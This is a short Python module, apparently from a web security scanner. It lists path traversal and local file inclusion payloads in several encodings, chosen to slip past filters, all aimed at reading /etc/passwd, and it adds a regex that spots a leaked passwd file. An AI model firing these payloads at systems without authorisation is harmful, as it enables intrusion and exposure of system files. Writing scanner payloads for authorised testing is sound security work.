"""Path traversal / LFI payloads and the /etc/passwd signature."""

from __future__ import annotations

import re

# A spread of encodings so an app that blocks one form may still fall to another.
TRAVERSALS: tuple[str, ...] = (
    "../../../../../../etc/passwd",
    "....//....//....//....//etc/passwd",
    "..%2f..%2f..%2f..%2f..%2fetc%2fpasswd",
    "%2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fpasswd",
    "/etc/passwd",
)

# The unmistakable shape of an /etc/passwd line: name:x:0:0:...
PASSWD_SIG = re.compile(r"root:[^:\n]*:0:0:", re.M)
